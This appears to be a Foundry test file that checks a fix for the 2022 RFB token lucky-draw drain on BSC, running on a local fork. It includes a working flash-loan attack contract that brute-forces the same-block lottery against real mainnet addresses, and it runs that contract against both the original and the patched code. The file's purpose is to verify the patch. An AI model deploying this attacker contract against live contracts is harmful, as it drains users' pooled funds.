// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the RFB ("Roast Football", BSC, Dec 2022) lucky-buyer drain.
//
// The fix (patch/fix.diff): a buy from the pair no longer draws the lottery in the same
// transaction from keccak256(block.number, block.timestamp, buyer, _balances[pair]). It only
// records a ticket (luckyTicketBlock / luckyTicketBNB); the ticket is drawn on the buyer's next
// buy or claimLucky() in a later block, seeded with blockhash(ticket block). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/RFB.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-RFB_exp --match-path test/RFB_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWBNBMin {
    function deposit() external payable;
    function withdraw(uint256) external;
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IRouterMin {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;

    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVMMin {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IRFBPatched {
    function luckyTicketBlock(address) external view returns (uint256);
    function luckyTicketBNB(address) external view returns (uint256);
    function luckyNum(address, uint256) external view returns (uint256);
    function claimLucky() external;
    function balanceOf(address) external view returns (uint256);
}

address constant RFB = 0x26f1457f067bF26881F311833391b52cA871a4b5;
IWBNBMin constant WBNB = IWBNBMin(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
address constant DISTRIBUTOR = 0x2BD049f1a6A4e93421D93d72AfB7Cb22Cd958c43;

/// The DeFiHackLabs attack from test/RFB_exp.sol (same constants, same calls), moved into
/// its own contract so it can run against both versions.
contract RFBAttacker {
    function run() external payable {
        IERC20Min(RFB).approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);
        payable(address(uint160(0))).transfer(address(this).balance);
        IDVMMin(DODO).flashLoan(20 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        WBNB.withdraw(20 * 1e18);
        for (uint256 i = 0; i < 50; i++) {
            try this.check(20 * 1e18 - i) {}
            catch {
                continue;
            }
        }
        WBNB.deposit{value: address(this).balance}();
        WBNB.transfer(DODO, 20 * 1e18);
    }

    function check(uint256 amount) public payable {
        uint256 BNBBalance = address(this).balance;
        BNBToRFB(amount);
        RFBToBNB();
        require(address(this).balance - BNBBalance > 0);
    }

    function BNBToRFB(uint256 amount) public payable {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = RFB;
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: amount}(0, path, address(this), block.timestamp);
    }

    function RFBToBNB() public payable {
        address[] memory path = new address[](2);
        path[0] = RFB;
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            IERC20Min(RFB).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    receive() external payable {}
}

contract RFBPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x26f1457f067bf26881f311833391b52ca871a4b5.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_649_423);
        vm.label(RFB, "RFB");
        vm.label(DISTRIBUTOR, "DividendDistributor");
        vm.label(DODO, "DODO DPP");
    }

    function _applyPatch() internal {
        vm.etch(RFB, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (RFBAttacker attacker, uint256 poolBefore) {
        poolBefore = DISTRIBUTOR.balance;
        attacker = new RFBAttacker();
        attacker.run();
    }

    /// Control: on the original code the search finds jackpot seeds and drains the Plazz pool.
    function test_vulnerable_jackpotBruteForced() public {
        (RFBAttacker attacker, uint256 poolBefore) = _attack();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Plazz pool lost (BNB)", poolBefore - DISTRIBUTOR.balance, 18);
        assertGt(profit, 12 ether, "vulnerable RFB should pay the brute-forced jackpots");
        // Two hits pay 9 + 1 BNB each; the sells' swapBack refills the pool by ~2.3 BNB.
        assertGt(poolBefore - DISTRIBUTOR.balance, 15 ether, "the pool pays out the brute-forced jackpots");
    }

    /// Patched: the same attack finds nothing to keep; the pool pays nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (RFBAttacker attacker, uint256 poolBefore) = _attack();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("patched: Plazz pool before (BNB)", poolBefore, 18);
        emit log_named_decimal_uint("patched: Plazz pool after (BNB)", DISTRIBUTOR.balance, 18);
        assertEq(profit, 0, "attacker must not profit");
        assertEq(address(attacker).balance, 0, "no BNB left over either");
        assertEq(DISTRIBUTOR.balance, poolBefore, "the Plazz pool pays nothing");
        // Every round-trip reverted, so not even a ticket survives.
        assertEq(IRFBPatched(RFB).luckyTicketBlock(address(attacker)), 0, "no ticket left behind");
    }

    function _honestBuy(address buyer, uint256 value) internal {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = RFB;
        vm.deal(buyer, buyer.balance + value);
        vm.prank(buyer);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: value}(0, path, buyer, block.timestamp);
    }

    /// Patched: an honest buy opens a ticket that pays out in a later block with the same tiers.
    function test_patched_honestBuyerTicketPaysLater() public {
        _applyPatch();
        IRFBPatched rfb = IRFBPatched(RFB);
        address alice = makeAddr("alice");

        uint256 poolBefore = DISTRIBUTOR.balance;
        _honestBuy(alice, 1 ether);
        uint256 ticketBlock = block.number;
        uint256 ticketBNB = rfb.luckyTicketBNB(alice);
        assertGt(rfb.balanceOf(alice), 0, "alice received RFB");
        assertEq(rfb.luckyTicketBlock(alice), ticketBlock, "the buy opened a ticket for this block");
        assertGt(ticketBNB, 0, "the ticket carries the buy's BNB value");
        assertLe(ticketBNB, 10 ether, "below the common-tier cap");
        assertEq(DISTRIBUTOR.balance, poolBefore, "nothing is paid in the buy's block");

        // Claiming in the same block does nothing: the seed (this block's hash) does not exist yet.
        vm.prank(alice);
        rfb.claimLucky();
        assertEq(rfb.luckyTicketBlock(alice), ticketBlock, "ticket still pending");

        // Next block: give the buy block a hash whose draw lands on the common tier (% 10 == 8).
        vm.roll(ticketBlock + 1);
        bytes32 h;
        uint256 randnum;
        for (uint256 i = 1; ; i++) {
            h = keccak256(abi.encode("rfb-patch", i));
            randnum = uint256(keccak256(abi.encodePacked(h, alice)));
            if (randnum % 10 == 8 && randnum % 100 != 88) break;
        }
        vm.setBlockhash(ticketBlock, h);

        uint256 aliceBefore = alice.balance;
        vm.prank(alice);
        rfb.claimLucky();
        emit log_named_decimal_uint("patched: ticket value (BNB)", ticketBNB, 18);
        emit log_named_decimal_uint("patched: alice prize (BNB)", alice.balance - aliceBefore, 18);
        assertEq(alice.balance - aliceBefore, ticketBNB * 90 / 100, "winner gets 90% of the ticket value");
        assertEq(poolBefore - DISTRIBUTOR.balance, ticketBNB * 90 / 100 + ticketBNB * 10 / 100, "pool pays winner + marketing");
        assertEq(rfb.luckyNum(alice, 0), randnum, "the drawn number is recorded");
        assertEq(rfb.luckyTicketBlock(alice), 0, "ticket settled");
        assertEq(rfb.luckyTicketBNB(alice), 0, "ticket cleared");

        // A settled ticket cannot be claimed twice.
        vm.prank(alice);
        rfb.claimLucky();
        assertEq(alice.balance - aliceBefore, ticketBNB * 90 / 100, "no second payout");
    }

    /// Patched: a losing draw pays nothing, and a ticket older than 256 blocks expires.
    function test_patched_losingAndExpiredTicketsPayNothing() public {
        _applyPatch();
        IRFBPatched rfb = IRFBPatched(RFB);
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        uint256 poolBefore = DISTRIBUTOR.balance;

        _honestBuy(bob, 1 ether);
        _honestBuy(carol, 1 ether);
        uint256 ticketBlock = block.number;

        vm.roll(ticketBlock + 1);
        bytes32 h;
        for (uint256 i = 1; ; i++) {
            h = keccak256(abi.encode("rfb-lose", i));
            uint256 r = uint256(keccak256(abi.encodePacked(h, bob)));
            if (r % 10 != 8) break; // a loss in every tier (luckyMultiplier == 1)
        }
        vm.setBlockhash(ticketBlock, h);
        vm.prank(bob);
        rfb.claimLucky();
        assertEq(rfb.luckyTicketBlock(bob), 0, "bob's ticket settled");
        assertEq(DISTRIBUTOR.balance, poolBefore, "a losing draw pays nothing");

        // carol waits more than 256 blocks: blockhash() is 0, the ticket expires unpaid.
        vm.roll(ticketBlock + 300);
        assertEq(blockhash(ticketBlock), bytes32(0), "the buy block's hash is out of reach");
        vm.prank(carol);
        rfb.claimLucky();
        assertEq(rfb.luckyTicketBlock(carol), 0, "carol's ticket cleared");
        assertEq(DISTRIBUTOR.balance, poolBefore, "an expired ticket pays nothing");
    }
}
